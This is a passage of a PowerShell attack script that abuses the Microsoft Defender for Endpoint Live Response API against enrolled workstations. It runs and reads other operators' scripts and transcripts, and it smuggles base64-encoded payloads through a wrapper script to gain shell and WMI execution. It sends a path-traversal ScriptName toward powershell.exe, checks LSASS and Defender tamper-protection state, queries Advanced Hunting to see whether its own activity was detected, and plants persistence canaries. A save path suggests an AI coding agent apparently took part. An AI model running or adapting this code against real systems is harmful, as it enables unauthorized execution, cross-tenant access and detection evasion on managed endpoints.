} catch { Log-Result "S5_EXEC_CONTEXT" "SUBMIT_FAIL" $_.Exception.Message }
Start-Sleep -Seconds 10

########################################################################
# S6: CROSS-OPERATOR SCRIPT EXECUTION
########################################################################
Write-Output "`n=== S6: CROSS-OPERATOR SCRIPTS ==="

# List ALL library scripts
try {
    $libResp = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/libraryfiles" -Headers $headers
    $allPS1 = $libResp.value | Where-Object { $_.fileName -like '*.ps1' }
    $nonSt3 = $allPS1 | Where-Object { $_.fileName -notlike 'st3_*' }
    Write-Output "  Total PS1: $($allPS1.Count), Non-st3: $($nonSt3.Count)"
    foreach ($s in $nonSt3 | Select-Object -First 10) {
        Write-Output "  SCRIPT: $($s.fileName) size=$($s.fileSize) created=$($s.creationTime) by=$($s.createdBy)"
    }
    Log-Result "S6_LIBRARY_LIST" "SUCCESS" "Total=$($allPS1.Count) NonSt3=$($nonSt3.Count)"

    # Try executing first non-st3 script
    if ($nonSt3.Count -gt 0) {
        $target = $nonSt3[0]
        Write-Output "  Attempting execution of: $($target.fileName)..."
        try {
            $resp = Submit-LR $ws2 $target.fileName $null "iter8_cross_op"
            $waited = Wait-LR $ws2 $resp.id 90
            if ($waited -and $waited.status -eq 'Succeeded') {
                $output = Get-LROutput $ws2 $resp.id
                Log-Result "S6_CROSS_EXEC" "SUCCESS" "Script=$($target.fileName) Output=$($output.Substring(0, [Math]::Min($output.Length, 500)))"
            } elseif ($waited) {
                Log-Result "S6_CROSS_EXEC" "FAILED" "Script=$($target.fileName) Status=$($waited.status)"
            } else {
                Log-Result "S6_CROSS_EXEC" "TIMEOUT" "Script=$($target.fileName)"
            }
        } catch { Log-Result "S6_CROSS_EXEC" "SUBMIT_FAIL" "Script=$($target.fileName) ERR=$($_.Exception.Message)" }
    }
} catch { Log-Result "S6_LIBRARY_LIST" "FAILED" $_.Exception.Message }
Start-Sleep -Seconds 10

########################################################################
# S7: READ OTHER OPERATORS' SCRIPTS
########################################################################
Write-Output "`n=== S7: OTHER OPERATORS' SCRIPTS ==="

$readOtherB64 = @'
$ErrorActionPreference = 'Continue'
Write-Output "=== OTHER_SCRIPTS ==="

$dlDir = "C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\Downloads"
$psoDir = "C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs"

# Read all .ps1 and .bin files in Downloads
if (Test-Path $dlDir) {
    $dlFiles = Get-ChildItem $dlDir -ErrorAction SilentlyContinue
    Write-Output "DOWNLOADS: $($dlFiles.Count) files"
    foreach ($f in $dlFiles) {
        Write-Output "`nFILE: $($f.Name) SIZE=$($f.Length) MOD=$($f.LastWriteTime.ToString('yyyy-MM-dd HH:mm'))"
        if ($f.Extension -eq '.ps1') {
            $content = Get-Content $f.FullName -TotalCount 30 -ErrorAction SilentlyContinue
            foreach ($line in $content) { Write-Output "  PS1> $line" }
        } elseif ($f.Extension -eq '.bin') {
            $bytes = [System.IO.File]::ReadAllBytes($f.FullName)
            $hexDump = ($bytes | Select-Object -First 64 | ForEach-Object { $_.ToString('X2') }) -join ' '
            Write-Output "  BIN_HEX: $hexDump"
            $entropy = 0
            $freq = @{}
            foreach ($b in $bytes) { if ($freq.ContainsKey($b)) { $freq[$b]++ } else { $freq[$b] = 1 } }
            foreach ($count in $freq.Values) {
                $p = $count / $bytes.Length
                $entropy -= $p * [Math]::Log($p, 2)
            }
            Write-Output "  BIN_ENTROPY=$([math]::Round($entropy, 2)) (>7.5 = likely encrypted)"
        }
    }
} else {
    Write-Output "DOWNLOADS: NOT_FOUND"
}

# Read PSScriptOutputs transcripts — extract commands
if (Test-Path $psoDir) {
    $psoFiles = Get-ChildItem $psoDir -ErrorAction SilentlyContinue | Sort-Object LastWriteTime -Descending
    Write-Output "`nTRANSCRIPTS: $($psoFiles.Count) files"
    foreach ($f in $psoFiles | Select-Object -First 3) {
        Write-Output "`nTRANSCRIPT: $($f.Name) SIZE=$($f.Length)"
        $content = Get-Content $f.FullName -TotalCount 20 -ErrorAction SilentlyContinue
        foreach ($line in $content) { Write-Output "  TRX> $line" }
    }
}

# Check for DataCollection
$dcDir = "C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\DataCollection"
if (Test-Path $dcDir) {
    $dcFiles = Get-ChildItem $dcDir -Recurse -ErrorAction SilentlyContinue
    Write-Output "`nDATA_COLLECTION: $($dcFiles.Count) files"
    foreach ($f in $dcFiles | Select-Object -First 10) {
        Write-Output "  DC: $($f.Name) SIZE=$($f.Length)"
    }
}

Write-Output "=== OTHER_SCRIPTS_DONE ==="
'@

$b64 = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($readOtherB64))
try {
    $resp = Submit-LR $ws2 'st3_b64exec.ps1' $b64 "iter8_other_scripts"
    $waited = Wait-LR $ws2 $resp.id 120
    if ($waited -and $waited.status -eq 'Succeeded') {
        $output = Get-LROutput $ws2 $resp.id
        Log-Result "S7_OTHER_SCRIPTS" "SUCCESS" $output
    } elseif ($waited) { Log-Result "S7_OTHER_SCRIPTS" "FAILED" "Status=$($waited.status)"
    } else { Log-Result "S7_OTHER_SCRIPTS" "TIMEOUT" "TIMEOUT" }
} catch { Log-Result "S7_OTHER_SCRIPTS" "SUBMIT_FAIL" $_.Exception.Message }
Start-Sleep -Seconds 10

########################################################################
# S8: CHILD PROCESS + INTERACTIVE SHELL CAPABILITIES
########################################################################
Write-Output "`n=== S8: CHILD PROCS + SHELL ==="

$shellB64 = @'
$ErrorActionPreference = 'Continue'
Write-Output "=== SHELL_CAPS ==="

# 1. CMD.exe with multiple commands
$cmdOut = cmd.exe /c "echo CMD_OK & whoami & hostname & ipconfig /all" 2>&1
Write-Output "CMD_RESULT:"
foreach ($line in $cmdOut) { Write-Output "  CMD> $line" }

# 2. PowerShell child with pipeline
$psOut = powershell.exe -NoProfile -Command "Get-Process | Sort-Object CPU -Descending | Select-Object -First 3 | Format-Table Name,Id,CPU -AutoSize | Out-String" 2>&1
Write-Output "`nPS_CHILD_RESULT:"
foreach ($line in $psOut) { Write-Output "  PS> $line" }

# 3. Process::Start with output capture
$psi = New-Object System.Diagnostics.ProcessStartInfo
$psi.FileName = "whoami.exe"
$psi.Arguments = "/priv"
$psi.RedirectStandardOutput = $true
$psi.UseShellExecute = $false
$p = [System.Diagnostics.Process]::Start($psi)
$stdout = $p.StandardOutput.ReadToEnd()
$p.WaitForExit()
Write-Output "`nPROCESS_START_RESULT:"
foreach ($line in ($stdout -split "`n" | Select-Object -First 15)) { Write-Output "  PROC> $line" }

# 4. WMI process create
$wmiResult = Invoke-CimMethod -ClassName Win32_Process -MethodName Create -Arguments @{CommandLine="cmd.exe /c echo WMI_EXEC_OK > $env:TEMP\wmi_iter8.txt"} -ErrorAction SilentlyContinue
Start-Sleep -Seconds 2
$wmiFile = "$env:TEMP\wmi_iter8.txt"
$wmiContent = if (Test-Path $wmiFile) { Get-Content $wmiFile -ErrorAction SilentlyContinue } else { "FILE_NOT_FOUND" }
Write-Output "`nWMI_EXEC: ReturnValue=$($wmiResult.ReturnValue) PID=$($wmiResult.ProcessId) FileContent=$wmiContent"
Remove-Item $wmiFile -Force -ErrorAction SilentlyContinue

# 5. .NET Process for network enumeration
$netstat = [System.Diagnostics.Process]::Start([System.Diagnostics.ProcessStartInfo]@{
    FileName = "netstat.exe"
    Arguments = "-ano"
    RedirectStandardOutput = $true
    UseShellExecute = $false
})
$netOut = $netstat.StandardOutput.ReadToEnd()
$netstat.WaitForExit()
$listening = ($netOut -split "`n" | Where-Object { $_ -match 'LISTENING' }).Count
$established = ($netOut -split "`n" | Where-Object { $_ -match 'ESTABLISHED' }).Count
Write-Output "`nNETWORK: LISTENING=$listening ESTABLISHED=$established"

# 6. Registry operations
$regOut = reg query "HKLM\SYSTEM\CurrentControlSet\Control\Lsa" /v "RunAsPPL" 2>&1
Write-Output "`nLSA_RUNASPPL: $regOut"

Write-Output "=== SHELL_CAPS_DONE ==="
'@

$b64 = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($shellB64))
try {
    $resp = Submit-LR $ws2 'st3_b64exec.ps1' $b64 "iter8_shell"
    $waited = Wait-LR $ws2 $resp.id 120
    if ($waited -and $waited.status -eq 'Succeeded') {
        $output = Get-LROutput $ws2 $resp.id
        Log-Result "S8_SHELL_CAPS" "SUCCESS" $output
    } elseif ($waited) { Log-Result "S8_SHELL_CAPS" "FAILED" "Status=$($waited.status)"
    } else { Log-Result "S8_SHELL_CAPS" "TIMEOUT" "TIMEOUT" }
} catch { Log-Result "S8_SHELL_CAPS" "SUBMIT_FAIL" $_.Exception.Message }
Start-Sleep -Seconds 10

########################################################################
# S9: SCRIPTLESS EXECUTION TESTS
########################################################################
Write-Output "`n=== S9: SCRIPTLESS EXECUTION ==="

$scriptlessTests = @(
    @{name='EMPTY'; scriptName=''; args_val=$null},
    @{name='INLINE'; scriptName='Write-Output EXEC'; args_val=$null},
    @{name='TRAVERSAL'; scriptName='..\..\..\Windows\System32\WindowsPowerShell\v1.0\powershell.exe'; args_val=$null},
    @{name='NONEXIST'; scriptName='nonexistent_random_script.ps1'; args_val=$null},
    @{name='SYSTEM'; scriptName='winrm.cmd'; args_val=$null},
    @{name='GETFILE'; scriptName=''; args_val=$null}
)

foreach ($test in $scriptlessTests) {
    Write-Output "  Testing $($test.name)..."
    try {
        $cmd = @{
            type = $(if ($test.name -eq 'GETFILE') { 'GetFile' } else { 'RunScript' })
            params = @(
                @{ key = 'ScriptName'; value = $test.scriptName }
            )
        }
        if ($test.args_val) { $cmd.params += @{ key = 'Args'; value = $test.args_val } }

        $commentVal = "iter8_scriptless_$($test.name)"
        $body = @{
            Commands = @($cmd)
            Comment = $commentVal
        }
        $resp = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machines/$ws2/runliveresponse" -Headers $headers -Method POST -Body ($body | ConvertTo-Json -Depth 5) -ContentType 'application/json'
        Log-Result "S9_$($test.name)" "ACCEPTED" "ActionId=$($resp.id) Status=$($resp.status)"
        # Cancel to not block
        try { Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineactions/$($resp.id)/cancel" -Headers $headers -Method POST -Body '{}' -ContentType 'application/json' | Out-Null } catch {}
    } catch {
        $errBody = $null
        try {
            $stream = $_.Exception.Response.GetResponseStream()
            $reader = New-Object System.IO.StreamReader($stream)
            $errBody = $reader.ReadToEnd()
        } catch {}
        Log-Result "S9_$($test.name)" "REJECTED" "ERR=$($_.Exception.Message) BODY=$errBody"
    }
    Start-Sleep -Seconds 5
}

########################################################################
# S10: ws4 (Win11) TESTS
########################################################################
Write-Output "`n=== S10: WS4 WIN11 TESTS ==="

$ws4TestB64 = @'
$ErrorActionPreference = 'Continue'
Write-Output "=== WS4_TESTS ==="

# 1. Identity
Write-Output "HOST=$env:COMPUTERNAME USER=$env:USERNAME PID=$PID"

# 2. LSASS PPL check
$lsass = Get-Process lsass -ErrorAction SilentlyContinue
Write-Output "LSASS_PID=$($lsass.Id)"

# 3. Defender state
$defPrefs = Get-MpPreference -ErrorAction SilentlyContinue
Write-Output "RT_PROTECTION=$($defPrefs.DisableRealtimeMonitoring -eq $false)"
Write-Output "BEHAVIOR_MONITOR=$($defPrefs.DisableBehaviorMonitoring -eq $false)"
Write-Output "TAMPER_PROTECT=$(Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows Defender\Features' -Name TamperProtection -ErrorAction SilentlyContinue | Select-Object -ExpandProperty TamperProtection)"

# 4. Forbidden chars execution proof
$semicolonResult = $null; $a = 1; $b = 2; $semicolonResult = $a + $b
Write-Output "SEMICOLON_CALC=$semicolonResult"

$pipeResult = @(1,2,3,4,5) | Where-Object { $_ -gt 3 } | Measure-Object -Sum | Select-Object -ExpandProperty Sum
Write-Output "PIPE_FILTER_SUM=$pipeResult"

$parenthResult = (Get-Date).DayOfWeek
Write-Output "PARENS_DAYOFWEEK=$parenthResult"

$hashResult = @{key1='val1'; key2='val2'}
Write-Output "HASHTABLE_COUNT=$($hashResult.Count)"

Write-Output "=== WS4_DONE ==="
'@

$b64 = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($ws4TestB64))
try {
    $resp = Submit-LR $ws4 'st3_b64exec.ps1' $b64 "iter8_ws4"
    $waited = Wait-LR $ws4 $resp.id 120
    if ($waited -and $waited.status -eq 'Succeeded') {
        $output = Get-LROutput $ws4 $resp.id
        Log-Result "S10_WS4" "SUCCESS" $output
    } elseif ($waited) { Log-Result "S10_WS4" "FAILED" "Status=$($waited.status)"
    } else { Log-Result "S10_WS4" "TIMEOUT" "TIMEOUT" }
} catch { Log-Result "S10_WS4" "SUBMIT_FAIL" $_.Exception.Message }
Start-Sleep -Seconds 10

########################################################################
# S11: ADVANCED HUNTING — VERIFY OUR ACTIVITY
########################################################################
Write-Output "`n=== S11: ADVANCED HUNTING VERIFICATION ==="

$ahQueries = @(
    @{name='OUR_PROCS'; query="DeviceProcessEvents | where Timestamp > ago(1h) | where InitiatingProcessFileName == 'SenseIR.exe' or InitiatingProcessParentFileName == 'SenseIR.exe' | summarize EventCount=count() by DeviceName, FileName, ActionType | order by EventCount desc | take 20"},
    @{name='OUR_ALERTS'; query="AlertInfo | where Timestamp > ago(1h) | join AlertEvidence on AlertId | summarize by AlertId, Title, Severity, Category, DeviceName | take 20"},
    @{name='DEFENDER_DETECTIONS'; query="DeviceEvents | where Timestamp > ago(1h) | where ActionType has 'AntivirusDetection' or ActionType has 'ExploitGuard' | project Timestamp, DeviceName, ActionType, FileName | take 20"},
    @{name='FILE_WRITES'; query="DeviceFileEvents | where Timestamp > ago(1h) | where InitiatingProcessFileName in ('powershell.exe','cmd.exe') and InitiatingProcessParentFileName == 'SenseIR.exe' | project Timestamp, DeviceName, ActionType, FileName, FolderPath | take 20"},
    @{name='NET_CONNS'; query="DeviceNetworkEvents | where Timestamp > ago(1h) | where InitiatingProcessFileName == 'powershell.exe' and InitiatingProcessParentFileName == 'SenseIR.exe' | project Timestamp, DeviceName, RemoteIP, RemotePort, RemoteUrl, InitiatingProcessFileName | take 20"}
)

foreach ($q in $ahQueries) {
    try {
        $body = @{ Query = $q.query } | ConvertTo-Json
        $result = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/advancedqueries/run" -Headers $headers -Method POST -Body $body -ContentType 'application/json'
        $rows = $result.Results
        $summary = "Rows=$($rows.Count)"
        if ($rows.Count -gt 0) {
            foreach ($r in $rows | Select-Object -First 5) {
                $summary += "`n$($r | ConvertTo-Json -Compress)"
            }
        }
        Log-Result "S11_$($q.name)" "SUCCESS" $summary
    } catch {
        Log-Result "S11_$($q.name)" "FAILED" $_.Exception.Message
    }
}

########################################################################
# S12: PERSISTENCE — CANARY WRITE + VERIFY
########################################################################
Write-Output "`n=== S12: PERSISTENCE TEST ==="

$canaryB64 = @'
$ErrorActionPreference = 'Continue'
Write-Output "=== CANARY_TEST ==="
$ts = (Get-Date).ToString('yyyy-MM-dd_HH-mm-ss')

# Write canaries to both dirs
$psoDir = "C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs"
$dlDir = "C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\Downloads"

$canaryContent = "ITER8_CANARY_$ts PID=$PID HOST=$env:COMPUTERNAME"

# PSScriptOutputs canary
$psoFile = "$psoDir\iter8_canary_$ts.txt"
try {
    $canaryContent | Out-File $psoFile -Force
    Write-Output "PSO_CANARY: WRITTEN to $psoFile"
    Write-Output "PSO_VERIFY: $(Get-Content $psoFile)"
} catch { Write-Output "PSO_CANARY: FAILED $($_.Exception.Message)" }

# Downloads canary
$dlFile = "$dlDir\iter8_canary_$ts.txt"
try {
    $canaryContent | Out-File $dlFile -Force
    Write-Output "DL_CANARY: WRITTEN to $dlFile"
    Write-Output "DL_VERIFY: $(Get-Content $dlFile)"
} catch { Write-Output "DL_CANARY: FAILED $($_.Exception.Message)" }

# Check for OLD canaries from previous iterations
$oldCanaries = @()
$oldCanaries += Get-ChildItem $psoDir -Filter "*canary*" -ErrorAction SilentlyContinue
$oldCanaries += Get-ChildItem $dlDir -Filter "*canary*" -ErrorAction SilentlyContinue
$oldCanaries += Get-ChildItem $psoDir -Filter "*iter*" -ErrorAction SilentlyContinue
$oldCanaries += Get-ChildItem $dlDir -Filter "*iter*" -ErrorAction SilentlyContinue
Write-Output "`nOLD_CANARIES: $($oldCanaries.Count)"
foreach ($c in $oldCanaries | Sort-Object LastWriteTime) {
    Write-Output "  $($c.Name) DIR=$($c.Directory.Name) SIZE=$($c.Length) MOD=$($c.LastWriteTime)"
}

Write-Output "=== CANARY_DONE ==="
'@

$b64 = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($canaryB64))
try {
    $resp = Submit-LR $ws2 'st3_b64exec.ps1' $b64 "iter8_canary"
    $waited = Wait-LR $ws2 $resp.id 120
    if ($waited -and $waited.status -eq 'Succeeded') {
        $output = Get-LROutput $ws2 $resp.id
        Log-Result "S12_CANARY" "SUCCESS" $output
    } elseif ($waited) { Log-Result "S12_CANARY" "FAILED" "Status=$($waited.status)"
    } else { Log-Result "S12_CANARY" "TIMEOUT" "TIMEOUT" }
} catch { Log-Result "S12_CANARY" "SUBMIT_FAIL" $_.Exception.Message }

########################################################################
# SAVE RESULTS
########################################################################
$elapsed = ((Get-Date) - $startTime).TotalSeconds
$passed = ($results.Values | Where-Object { $_.Status -eq 'SUCCESS' }).Count
$failed = ($results.Values | Where-Object { $_.Status -in @('FAILED','TIMEOUT','SUBMIT_FAIL') }).Count
$other = ($results.Values | Where-Object { $_.Status -notin @('SUCCESS','FAILED','TIMEOUT','SUBMIT_FAIL') }).Count

Write-Output "`n=== SAVING RESULTS ==="
Write-Output "PASSED=$passed FAILED=$failed OTHER=$other TOTAL=$($results.Count) ELAPSED=$($elapsed)s"

$results | ConvertTo-Json -Depth 5 | Out-File "C:\Users\akefa\.claude\plans\iter10_iter8_results.txt" -Encoding UTF8
Write-Output "SAVED: iter10_iter8_results.txt"
Write-Output "DONE"
